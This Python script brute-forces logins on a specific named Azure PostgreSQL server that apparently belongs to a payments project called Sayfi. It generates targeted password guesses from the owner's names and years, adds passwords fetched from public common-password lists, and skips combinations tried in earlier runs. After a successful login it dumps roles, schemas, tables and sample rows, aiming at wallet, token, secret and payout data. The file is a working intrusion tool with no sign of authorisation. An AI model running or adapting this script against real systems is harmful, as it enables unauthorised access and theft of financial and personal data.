#!/usr/bin/env python3
# R51 sayfi-db (Azure PostgreSQL) bounded online auth sweep.
# Read-only on success. No tokens/secrets embedded. Deterministic schedule.
import os, sys, time, json, re, urllib.request

HOST = os.environ.get("PGHOST", "sayfi-db.postgres.database.azure.com")
PORT = int(os.environ.get("PGPORT", "5432"))
START = int(os.environ.get("START", "0"))
COUNT = int(os.environ.get("COUNT", "40"))
BUDGET_SEC = int(os.environ.get("BUDGET_SEC", "3150"))
SLEEP = float(os.environ.get("SLEEP", "0.2"))
RUN_TAG = os.environ.get("RUN_TAG", "r51")

USERS = ["sayfi","sayfiadmin","sayfi_admin","postgres","sayfidb","sayfi-db","sayfi_ops","sayfiops",
         "seun","admin","pgadmin","ops","sayfi_db","seunontech","madebyseun","seunont","sayfi_prod",
         "sayfidbadmin","sayfiweb","sayfi_web","sayfiapp","root","web","daemon","helios"]

BASES = ["sayfi","Sayfi","SAYFI","seun","Seun","SEUN","sayfiadmin","sayfi_admin","sayfiops","sayfi_ops",
         "sayfidb","sayfi_db","sayfi-db","seunontech","SeunOnTech","madebyseun","MadeBySeun","sayfiweb",
         "sayfi_web","sayfiapp","usesayfi","sayfi.xyz","lagos","Lagos","solana","Solana","helios","Helios",
         "gateway","Gateway","money","Money","wallet","Wallet","pay","Pay","payments","Payments",
         "presentation","Presentation","treasury","Treasury","ops","Ops","admin","Admin","database",
         "Database","postgres","Postgres","root","Root","Sayfi@2026","Sayfi@2027","sayfi@2026","sayfi@2027",
         "sayfi2024","sayfi2025","sayfi2026","sayfi2027","Sayfi2024","Sayfi2025","Sayfi2026","Sayfi2027",
         "Seun@2026","Seun@2027","Seun2026","Seun2027","Seun2026!","Seun@123","seun@2026","seun2026"]

SUFFIXES = ["2026","2027","2026!","2027!","@2026","@2027","2026@","2027@","2026#","2027#","2026$","2027$",
            "#2026","#2027","$2026","$2027","@2026!","@2027!","2026@!","2027@!","2026!@#","2027!@#",
            ".2026",".2027","_2026","_2027","-2026","-2027","2026.","2027.","2026_","2027_","2026-","2027-",
            "2025","2025!","@2025","2025@","2024","2024!","@2024","2024@","123","1234","12345","123456",
            "1","12","01","007","!","@","#","$",".","_","-","!@#","@123","#123","!2026","!2027","!2025",
            "@1234","123!","123@","1234!","12345!","123456!","456","789","1990","1991","1992","1993",
            "1995","1998","2000","2020","2021","2022","2023","@2023","@2022","@2021","@2020",
            "2026$$","2026@@","2027$$","2027@@","@2026#","@2027#"]

R6_TRIED = {("sayfi","sayfi"),("sayfi","sayfi-db"),("sayfi","sayfi123"),("sayfi","Sayfi2026!"),
            ("sayfi","sayfi2026"),("sayfi","sayfi@2026"),("sayfiadmin","sayfi"),("sayfiadmin","Sayfi2026!"),
            ("sayfi_admin","sayfi"),("sayfi_admin","Sayfi2026!"),("sayfi_ops","sayfi"),("sayfi_ops","sayfi_ops"),
            ("sayfi_ops","Sayfi2026!"),("ops","sayfi"),("ops","ops"),("postgres","sayfi"),
            ("postgres","postgres"),("sayfidb","sayfidb"),("sayfi-db","sayfi-db"),("sayfi","sayfi-db-2026")}

def classes(p):
    c = 0
    if re.search(r'[a-z]', p): c += 1
    if re.search(r'[A-Z]', p): c += 1
    if re.search(r'[0-9]', p): c += 1
    if re.search(r'[^a-zA-Z0-9]', p): c += 1
    return c

def gen_templates(mincls):
    out, seen = [], set()
    for b in BASES:
        forms = [b, b.capitalize(), b.upper()]
        if b.isupper(): forms = [b, b.capitalize(), b.lower()]
        for s in SUFFIXES:
            for f in forms:
                p = f + s
                if p in seen: continue
                if 8 <= len(p) <= 63 and classes(p) >= mincls:
                    seen.add(p); out.append(p)
    return out

COMMON_URLS = [
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/Pwdb_top-10000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10k-most-common.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/probable-v2_top-12000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/xato-net-10-million-passwords-10000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/darkweb2017_top-10000.txt",
]

CURATED = [
    "Sayfi2026!", "Sayfi@2026", "Sayfi2026", "Sayfi@2027", "Sayfi2027!", "Sayfi@2026!", "Sayfi#2026",
    "Sayfi$2026", "Sayfi.2026", "Sayfi_2026", "Sayfi-2026", "sayfi@2026!", "sayfi2026!", "sayfi@2026",
    "Sayfi2025!", "Sayfi@2025", "Sayfi2025", "Sayfi@2024", "Sayfi2024!", "Sayfi@2026#",
    "Seun@2026", "Seun2026!", "Seun@2027", "Seun2027!", "Seun2026", "Seun@2025", "seun@2026", "Seun@123",
    "Seun@1234", "Seun@1990", "Seun@1995", "SeunOnTech@2026", "SeunOnTech2026!", "madebyseun@2026",
    "MadeBySeun@2026", "MadeBySeun2026!", "sayfiadmin@2026", "SayfiAdmin@2026", "sayfiadmin2026!",
    "sayfi_admin@2026", "sayfi_ops@2026", "SayfiOps@2026", "sayfiops@2026", "Password@123", "Password123!",
    "Password@2026", "Password2026!", "Admin@123", "Admin123!", "Admin@2026", "Admin2026!", "P@ssw0rd",
    "P@ssw0rd!", "Passw0rd!", "Welcome@123", "Welcome@2026", "Qwerty@123", "Root@123", "Test@123",
]

LEET_MAP = {"a": "@", "e": "3", "i": "1", "o": "0", "s": "$"}

def leet(w, mode=0):
    out = []
    for i, ch in enumerate(w):
        l = ch.lower()
        if l in LEET_MAP and ((mode == 0 and i in (0, 2, 4)) or (mode == 1 and i in (1, 3)) or (mode == 2 and l in "aso")):
            out.append(LEET_MAP[l])
        else:
            out.append(ch)
    return "".join(out)

def fetch_common_words(limit=4000):
    words, seen = [], set()
    for url in COMMON_URLS:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8.5"})
            data = urllib.request.urlopen(req, timeout=30).read().decode("utf-8", "replace")
        except Exception as e:
            print("R51_COMMON_FETCH_ERR url=%s err=%s" % (url, str(e)[:120]), flush=True)
            continue
        n = 0
        for line in data.splitlines():
            p = line.strip()
            if not p or len(p) > 40: continue
            if re.fullmatch(r'[A-Za-z][A-Za-z0-9]{4,19}', p):
                pl = p.lower()
                if pl not in seen:
                    seen.add(pl); words.append(pl); n += 1
                    if len(words) >= limit: break
        print("R51_COMMON_FETCH_OK url=%s words=%d new=%d" % (url, len(words), n), flush=True)
        if len(words) >= limit: break
    return words

def gen_common_pws(words):
    # 1) raw common entries passing complexity
    out, seen = [], set()
    for w in words:
        for p in (w, w.capitalize(), w.upper()):
            if 8 <= len(p) <= 63 and classes(p) >= 3 and p not in seen:
                seen.add(p); out.append(p)
    # 2) mutated common words with complexity
    msuf = ["1!", "123!", "@123", "@1234", "@2026", "2026!", "2026@", "@2025", "2025!", "@2024", "2024!",
            "123", "1234", "@12345", "!@#", "#2026", "2026#", "2027!", "@2027", "007!", "1@23"]
    words2 = [w for w in words[:1500] if 3 <= len(w) <= 16]
    for w in words2:
        for s in msuf:
            bases = [w.capitalize(), w.upper() if len(w) <= 8 else w.capitalize(), w]
            if s[0].isalpha() or s[0].isdigit():
                bases.append(leet(w))
                bases.append(leet(w).capitalize())
            for b in bases:
                p = b + s
                if 8 <= len(p) <= 63 and classes(p) >= 3 and p not in seen:
                    seen.add(p); out.append(p)
    return out

def build_passwords():
    t1 = gen_templates(3)
    common = gen_common_pws(fetch_common_words())
    t3 = gen_templates(2)
    tp = []
    seen = set()
    def add(p):
        if p not in seen:
            seen.add(p); tp.append(p)
    for p in CURATED: add(p)
    for p in t1[:350]: add(p)
    for p in common[:450]: add(p)
    for p in t1[350:]: add(p)
    for p in common[450:]: add(p)
    for p in t3: add(p)
    return tp[:2800]

def build_schedule(pw):
    rows = []
    for ui, u in enumerate(USERS):
        w = 1.12 ** ui
        for pi, p in enumerate(pw):
            if (u, p) in R6_TRIED: continue
            rows.append((pi * w, ui, pi))
    rows.sort()
    return [(USERS[ui], pw[pi]) for _, ui, pi in rows]

def dump_str(v):
    if isinstance(v, (bytes, bytearray)):
        try: return v.decode('utf-8','replace')
        except Exception: return repr(v)
    if v is None: return None
    if isinstance(v, (str, int, float, bool)): return v
    return str(v)

def enumerate_db(conn, u, p, log):
    def w(s):
        print(s, flush=True); log.append(s)
    def q(c, sql, timeout=15000):
        cur = c.cursor()
        cur.execute("SET statement_timeout = %s", (timeout,))
        cur.execute(sql)
        cols = [d[0] for d in cur.description] if cur.description else []
        rows = cur.fetchall() if cur.description else []
        cur.close()
        return cols, rows
    w(" ")
    w("=== R51_FOUND_OK user=%s pass=%s ===" % (u, p))
    try:
        cols, rows = q(conn, "select current_user, current_database(), version(), inet_server_addr()::text, inet_client_addr()::text, current_setting('server_version')")
        for r in rows: w("R51_SERVER " + json.dumps([dump_str(x) for x in r]))
    except Exception as e:
        w("R51_SERVER_ERR " + str(e)[:200])
    for label, sql in [
        ("DBS", "select datname, pg_size_pretty(pg_database_size(datname)) from pg_database order by 1"),
        ("ROLES", "select rolname, rolsuper, rolcanlogin, rolcreatedb, rolbypassrls, rolreplication from pg_roles order by 1"),
        ("SCHEMAS", "select nspname, pg_get_userbyid(nspowner) from pg_namespace where nspname not like 'pg_%' and nspname <> 'information_schema' order by 1"),
        ("EXTENSIONS", "select extname, extversion from pg_extension order by 1"),
    ]:
        try:
            cols, rows = q(conn, sql)
            w("R51_%s cols=%s" % (label, cols))
            for r in rows: w("R51_%s %s" % (label, json.dumps([dump_str(x) for x in r])))
        except Exception as e:
            w("R51_%s_ERR %s" % (label, str(e)[:200]))
    try:
        _, rows = q(conn, "select datname from pg_database where datname not in ('template0','template1') order by 1")
        dbs = [r[0] for r in rows]
    except Exception as e:
        dbs = []; w("R51_DBLIST_ERR " + str(e)[:200])
    import psycopg2
    interest = re.compile(r'invit|session|operator|user|pay|link|config|setting|treasury|wallet|fee|key|secret|account|merchant|payout|withdraw|transact|trade|revenue|infra|admin|auth|passkey|cred|token|balance|order|deposit|swap|webhook|event|log|audit|job|cluster|node|rpc|chain|asset', re.I)
    total_bytes = 0
    MAX_BYTES = 2_500_000
    for db in dbs:
        c2 = None
        try:
            c2 = psycopg2.connect(host=HOST, port=PORT, dbname=db, user=u, password=p, sslmode='require', connect_timeout=10, application_name='r51probe')
            w("=== R51_DB_START db=%s ===" % db)
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name from information_schema.tables where table_schema not in ('pg_catalog','information_schema') order by 1")
                tabs = [r[0] for r in rows]
                w("R51_TABLES db=%s n=%d list=%s" % (db, len(tabs), ",".join(tabs[:400])))
            except Exception as e:
                w("R51_TABLES_ERR " + str(e)[:200]); tabs = []
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name||'|'||column_name||'|'||data_type from information_schema.columns where table_schema not in ('pg_catalog','information_schema') order by table_schema, table_name, ordinal_position")
                for r in rows: w("R51_COL db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_COLS_ERR " + str(e)[:200])
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name from information_schema.views where table_schema not in ('pg_catalog','information_schema') order by 1")
                for r in rows: w("R51_VIEW db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_VIEWS_ERR " + str(e)[:200])
            try:
                _, rows = q(c2, "select n.nspname||'.'||p.proname||'('||pg_get_function_identity_arguments(p.oid)||')' from pg_proc p join pg_namespace n on n.oid=p.pronamespace where n.nspname not in ('pg_catalog','information_schema') order by 1 limit 200")
                for r in rows: w("R51_FUNC db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_FUNCS_ERR " + str(e)[:200])
            for t in tabs:
                s, _, tn = t.partition('.')
                ident = '"%s"."%s"' % (s.replace('"','""'), tn.replace('"','""'))
                try:
                    _, rows = q(c2, "select count(*) from %s" % ident, timeout=8000)
                    w("R51_COUNT db=%s t=%s n=%s" % (db, t, rows[0][0]))
                except Exception as e:
                    w("R51_COUNT_ERR db=%s t=%s %s" % (db, t, str(e)[:120]))
                try:
                    cur = c2.cursor()
                    cur.execute("SET statement_timeout = 12000")
                    cur.execute("select row_to_json(t) from (select * from %s limit 5) t" % ident)
                    nrow = 0
                    for (js,) in cur.fetchall():
                        line = "R51_ROW db=%s t=%s %s" % (db, t, json.dumps(js, default=str))
                        total_bytes += len(line)
                        if total_bytes <= MAX_BYTES:
                            w(line)
                        nrow += 1
                    cur.close()
                    if nrow == 0: w("R51_ROW_EMPTY db=%s t=%s" % (db, t))
                except Exception as e:
                    w("R51_ROW_ERR db=%s t=%s %s" % (db, t, str(e)[:160]))
            w("=== R51_DB_END db=%s ===" % db)
        except Exception as e:
            w("R51_DB_CONN_ERR db=%s %s" % (db, str(e)[:200]))
        finally:
            if c2 is not None:
                try: c2.close()
                except Exception: pass
    w("=== R51_ENUM_DONE bytes=%d ===" % total_bytes)

def main():
    t_start = time.time()
    import psycopg2
    pw = build_passwords()
    sched = build_schedule(pw)
    print("R51_%s CONFIG host=%s port=%d users=%d pw_pool=%d combos=%d start=%d count=%d budget=%ds sleep=%.2f" % (
        RUN_TAG, HOST, PORT, len(USERS), len(pw), len(sched), START, COUNT, BUDGET_SEC, SLEEP), flush=True)
    print("R51_%s PW_POOL_HEAD %s" % (RUN_TAG, json.dumps(pw[:12])), flush=True)
    print("R51_%s SCHED_HEAD %s" % (RUN_TAG, json.dumps(sched[START:START+8])), flush=True)
    end = START + COUNT
    if end > len(sched): end = len(sched)
    done = 0; err_streak = 0; ok = False; stopped = None
    for idx in range(START, end):
        if time.time() - t_start > BUDGET_SEC:
            stopped = "TIME_BUDGET"; break
        u, p = sched[idx]
        t0 = time.time(); result = None; conn = None
        for attempt in range(3):
            try:
                conn = psycopg2.connect(host=HOST, port=PORT, dbname='postgres', user=u, password=p,
                                        sslmode='require', connect_timeout=10, application_name='r51probe')
                conn.autocommit = True
                result = "OK"; break
            except psycopg2.OperationalError as e:
                msg = str(e).strip().replace('\n', ' ')
                if 'password authentication failed' in msg:
                    result = "AUTHFAIL"; break
                result = "ERR " + msg[:200]
                time.sleep(2 if attempt == 0 else 8)
            except Exception as e:
                result = "EXC " + str(e)[:200]
                time.sleep(2 if attempt == 0 else 8)
        el = time.time() - t0
        if result == "AUTHFAIL":
            err_streak = 0
            print("R51_%s #%d u=%s p=%s %s %.2fs" % (RUN_TAG, idx, u, p, result, el), flush=True)
        elif result == "OK":
            print("R51_%s #%d u=%s p=%s %s %.2fs" % (RUN_TAG, idx, u, p, result, el), flush=True)
            ok = True; done += 1
            log = []
            try:
                enumerate_db(conn, u, p, log)
            except Exception as e:
                print("R51_ENUM_EXC " + str(e)[:300], flush=True)
            try: conn.close()
            except Exception: pass
            break
        else:
            err_streak += 1
            print("R51_%s #%d u=%s p=%s %s %.2fs" % (RUN_TAG, idx, u, p, result, el), flush=True)
            if err_streak >= 3:
                print("R51_%s BACKOFF 15s err_streak=%d" % (RUN_TAG, err_streak), flush=True)
                time.sleep(15); err_streak = 0
        done += 1
        rem = SLEEP - (time.time() - t0)
        if rem > 0: time.sleep(rem)
        if idx % 100 == 0:
            elsum = time.time() - t_start
            print("R51_%s PROGRESS idx=%d done=%d elapsed=%.1fs rate=%.2f/s" % (RUN_TAG, idx, done, elsum, done / max(elsum, 0.001)), flush=True)
    print("R51_%s DONE ok=%s attempted=%d range=[%d,%d) stopped=%s elapsed=%.1fs rate=%.2f/s" % (
        RUN_TAG, ok, done, START, START + done, stopped, time.time() - t_start, done / max(time.time() - t_start, 0.001)), flush=True)
    if not ok:
        print("R51_%s NEXT_START=%d" % (RUN_TAG, START + done), flush=True)

if __name__ == "__main__":
    main()
